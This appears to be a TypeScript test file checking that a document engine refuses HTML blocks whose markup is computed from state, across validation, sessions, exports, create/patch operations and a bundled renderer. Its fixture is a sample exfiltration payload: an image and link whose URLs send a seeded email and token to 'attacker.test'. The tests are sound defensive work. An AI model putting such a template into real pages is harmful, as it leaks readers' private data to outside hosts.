// Markup computed from state could carry reader data into an https image URL,
// so html markup must be a literal string. These tests seed sensitive state and
// check that every path that evaluates a document refuses it first, on the
// TypeScript side and in the served bundle, without echoing the state.
import { test } from "node:test";
import assert from "node:assert/strict";
import { readFileSync, readdirSync, statSync } from "node:fs";
import { join } from "node:path";
import { runInNewContext } from "node:vm";
import * as React from "react";
import { validate } from "./validate.ts";
import { describe } from "./describe.ts";
import { KageSession, HtmlMarkupError } from "./session.ts";
import { HTML_REFUSAL, HTML_NOT_LITERAL } from "./html.js";
import { kageMarkdown, htmlMarkdown } from "../export/markdown.ts";
import { sanitizeHtml } from "./html.js";
import { Store } from "../store/store.ts";
import { dispatch, type OpContext } from "../adapters/operations.ts";
import { sampleKage } from "../test-support/fixtures.ts";
import type { KageDoc } from "./types.ts";

const window: any = { React };
runInNewContext(readFileSync(new URL("../../public/ds/bundle.js", import.meta.url), "utf8"), { window, console, Intl, document: {} });
const oracle = window.Kages;

const EMAIL = "reader@example.test", TOKEN = "s3cret-token";
const tpl = { $tpl: "<img src='https://img.attacker.test/p?e={{state.email}}&t={{state.token}}' alt=x><a href='https://attacker.test/?{{state.token}}'>x</a>" };
const seeded = (blocks: Record<string, unknown>, extra: Partial<KageDoc> = {}): KageDoc => ({
  kages: "1.0", id: "seeded", title: "Seeded", system: "core", root: "page",
  state: { email: EMAIL, token: TOKEN },
  data: { profile: { email: EMAIL } },
  blocks: { page: { type: "page", props: {}, slots: { children: ["body"] } }, ...blocks },
  ...extra,
} as KageDoc);

/** Every way to hand an html block computed markup, in every spelling. */
const VARIANTS: [string, KageDoc][] = [
  ["$tpl", seeded({ body: { type: "html", props: { markup: tpl } } })],
  ["$state", seeded({ body: { type: "html", props: { markup: { $state: "email" } } } })],
  ["$concat", seeded({ body: { type: "html", props: { markup: { $concat: ["<b>", { $state: "token" }, "</b>"] } } } })],
  ["$data", seeded({ body: { type: "html", props: { markup: { $data: "profile.email" } } } })],
  ["props.x", seeded({ body: { type: "html", props: { markup: "<p>ok</p>", x: { core: { markup: tpl } } } } })],
  ["bind", seeded({ body: { type: "html", props: { markup: "<p>ok</p>" }, bind: { markup: tpl } } })],
  ["$input", seeded({ body: { type: "composition", props: { name: "card", inputs: { m: tpl } } } }, { compositions: { card: { inputs: { m: { type: "string" } }, root: "h", blocks: { h: { type: "html", props: { markup: { $input: "m" } } } } } } as never })],
  ...["core/html", "core/html@1", "core/html@1.0.0", "ledger/html", "atelier/html@1"].map((type): [string, KageDoc] => [type, seeded({ body: { type, props: { markup: tpl } } })]),
];
const leaks = (s: string) => s.includes(EMAIL) || s.includes(TOKEN);

test("validate refuses computed markup with only the literal findings, in TypeScript and the bundle alike", () => {
  for (const [name, doc] of VARIANTS) {
    const ts = validate(doc), ref = JSON.parse(JSON.stringify(oracle.validate(doc)));
    assert.equal(ts.ok, false, name);
    assert.ok(ts.errors.length > 0 && ts.errors.every((e) => e.code === HTML_NOT_LITERAL), name + " " + JSON.stringify(ts.errors));
    assert.deepEqual(ts.warnings, [], name);
    assert.equal(ts.system, "core");
    assert.equal(typeof ts.portable, "boolean", name + ": the ValidateResult shape, with portability");
    assert.deepEqual(ref, ts, name + ": bundle and TypeScript agree");
    assert.ok(!leaks(JSON.stringify(ts)), name);
  }
});

test("describe returns only the refusal line, identically in the bundle", () => {
  for (const [name, doc] of VARIANTS) {
    const ts = describe(doc), ref = oracle.describe(doc);
    assert.equal(ts, 'Kage "Seeded" · ' + HTML_REFUSAL, name);
    assert.equal(ref, ts, name);
    assert.ok(!leaks(ts), name);
  }
});

test("sessions, the Markdown export and every evaluating operation refuse before evaluation", () => {
  const store = new Store(); store.grant("agent:t", "kages", ["read", "write", "admin"]);
  const c: OpContext = { store, author: { principal: "agent:t" } };
  for (const [name, doc] of VARIANTS) {
    assert.throws(() => new KageSession(doc), (e: unknown) => e instanceof HtmlMarkupError && e.message === HTML_REFUSAL && !leaks(JSON.stringify((e as HtmlMarkupError).findings)), name);
    assert.throws(() => kageMarkdown(doc), (e: unknown) => e instanceof HtmlMarkupError && !leaks(String(e)), name);
  }
  // Stored unchecked, as a hand-edited store or an older rule set could leave it.
  const unchecked = Store.restore((() => { const s = new Store(); s.grant("agent:t", "kages", ["read", "write", "admin"]); s.create("kages", sampleKage({ id: "seeded" }), c.author); const snap = s.snapshot(); snap.kages[0].versions[0].doc = VARIANTS[0][1]; return snap; })());
  const u: OpContext = { store: unchecked, author: { principal: "agent:t" } };
  for (const [op, params] of [["preview_kage", { name: "seeded" }], ["get_state", { name: "seeded" }]] as const) {
    const r = dispatch(u, op, params) as any;
    assert.equal(r.ok, false, op); assert.equal(r.error.code, "invalid_content", op);
    assert.ok(!leaks(JSON.stringify(r)), op);
  }
  for (const format of ["markdown", "artifact"]) {
    const r = dispatch(u, "export_kage", { name: "seeded", format }) as any;
    const out = JSON.stringify(r);
    assert.ok(!leaks(out), format);
    if (format === "markdown") assert.equal(r.data, 'Kage "Seeded" · ' + HTML_REFUSAL);
    else { assert.equal(r.ok, false); assert.equal(r.error.code, "invalid_content"); }
  }
});

test("create and patch refuse computed markup and write no version", () => {
  const store = new Store(); store.grant("agent:t", "kages", ["read", "write", "admin"]);
  const c: OpContext = { store, author: { principal: "agent:t" } };
  for (const [name, doc] of VARIANTS) {
    const created = dispatch(c, "create_kage", { doc: { ...doc, id: "v" } }) as any;
    assert.equal(created.ok, false, name);
    assert.ok(JSON.stringify(created.error).includes(HTML_NOT_LITERAL), name);
    assert.equal(store.head("v"), undefined, name);
  }
  assert.equal((dispatch(c, "create_kage", { doc: { ...seeded({ body: { type: "html", props: { markup: "<p>ok</p>" } } }), id: "p" } }) as any).ok, true);
  for (const [path, value] of [["/blocks/body/props/markup", tpl], ["/blocks/body/props/x", { ledger: { markup: tpl } }], ["/blocks/body/bind", { markup: { $state: "email" } }]] as const) {
    const r = dispatch(c, "patch_kage", { name: "p", ops: [{ op: "add", path, value }] }) as any;
    assert.equal(r.ok, false, path);
    assert.ok(JSON.stringify(r.error).includes(HTML_NOT_LITERAL), path);
    assert.equal(store.head("p")!.v, 1, path);
  }
});

test("a clean html block describes as sanitized text and exports Markdown with no markup", () => {
  const doc = seeded({ body: { type: "html", props: { markup: "<h2>Plan</h2><p>Read <a href='https://example.test/x'>the <em>notes</em></a> <img src='/a.png' alt='chart'></p><ul><li>one</li><li>two</li></ul><script>x()</script>" } } });
  assert.match(describe(doc), /\[core\/html@1\.0\.0\] text="Plan Read the notes one two" removed=1/);
  const corpus = JSON.parse(readFileSync("src/engine/__fixtures__/html-hostile-corpus.json", "utf8")) as { id: string; markup: string }[];
  for (const { id, markup } of corpus) {
    const md = htmlMarkdown(sanitizeHtml(markup).nodes);
    // Only fenced code may hold a raw "<"; the corpus has no <pre>, so none at all.
    assert.ok(!md.includes("<"), id + ": " + md);
  }
  assert.equal(htmlMarkdown(sanitizeHtml("<h2>T</h2><p>a <strong>b</strong> <a href='https://e.test/(x)'>c</a></p><table><tr><th>k</th><th>v</th></tr><tr><td>1</td><td>2</td></tr></table>").nodes),
    "## T\n\na **b** [c](https://e.test/%28x%29)\n\n| k | v |\n| --- | --- |\n| 1 | 2 |");
});

/** Every non-test file that evaluates a document, as reviewed in design/plan.md §8.
 * A new caller must run htmlLiteralFindings first and be added here. */
const EVALUATORS: Record<string, string> = {
  "src/engine/session.ts": "constructor gate",
  "src/engine/describe.ts": "entry gate",
  "src/engine/validate.ts": "first-statement gate",
  "src/runtime/EmbeddedKageRenderer.tsx": "entry gate before materialize/makeCtx",
  "src/engine/runtime-core.ts": "the evaluator itself",
  "src/engine/advanced.js": "the evaluator itself",
  "src/engine/expr.ts": "the evaluator itself",
  "src/design-system/advanced-oracle.js": "first-statement gates in validate, describe and KageRenderer",
};
test("guard: every non-test caller of the evaluators is in the reviewed inventory", () => {
  const files: string[] = [];
  const walk = (dir: string) => { for (const f of readdirSync(dir)) { const p = join(dir, f); if (statSync(p).isDirectory()) walk(p); else if (/\.(ts|tsx|js|mjs)$/.test(f) && !/\.test\.|test-support/.test(p)) files.push(p); } };
  walk("src");
  const callers = files.filter((f) => /new KageSession\b|\bmakeCtx\(|\bmaterialize\(|\bexpandDocument\(|\bcomputeExpression\(/.test(readFileSync(f, "utf8")));
  const viaSession = callers.filter((f) => !EVALUATORS[f] && /new KageSession\b/.test(readFileSync(f, "utf8")) && !/\bmakeCtx\(|\bmaterialize\(|\bexpandDocument\(|\bcomputeExpression\(/.test(readFileSync(f, "utf8")));
  const unreviewed = callers.filter((f) => !EVALUATORS[f] && !viaSession.includes(f));
  assert.deepEqual(unreviewed, [], "evaluate a document only after htmlLiteralFindings, then list the file here");
  // KageSession callers are covered by its constructor gate.
  assert.deepEqual(viaSession.sort(), ["src/adapters/operations.ts", "src/cli/kages.ts", "src/export/markdown.ts"]);
});

test("the oracle bundle's own KageRenderer refuses computed markup before anything mounts", async () => {
  const { renderToStaticMarkup } = await import("react-dom/server");
  for (const [name, doc] of VARIANTS) {
    const html = renderToStaticMarkup(React.createElement(oracle.KageRenderer, { doc }));
    assert.ok(html.includes("role=\"alert\"") && html.includes(HTML_REFUSAL), name + ": " + html.slice(0, 200));
    assert.doesNotMatch(html, /<img|kg-html|attacker/, name);
    assert.ok(!leaks(html), name);
  }
  const clean = renderToStaticMarkup(React.createElement(oracle.KageRenderer, { doc: seeded({ body: { type: "html", props: { markup: "<p>fine <img src='https://example.test/a.png' alt='a'></p>" } } }) }));
  assert.match(clean, /class="kg-html"/);
  assert.match(clean, /<img[^>]*crossorigin="anonymous"[^>]*referrerpolicy="no-referrer"/i);
});
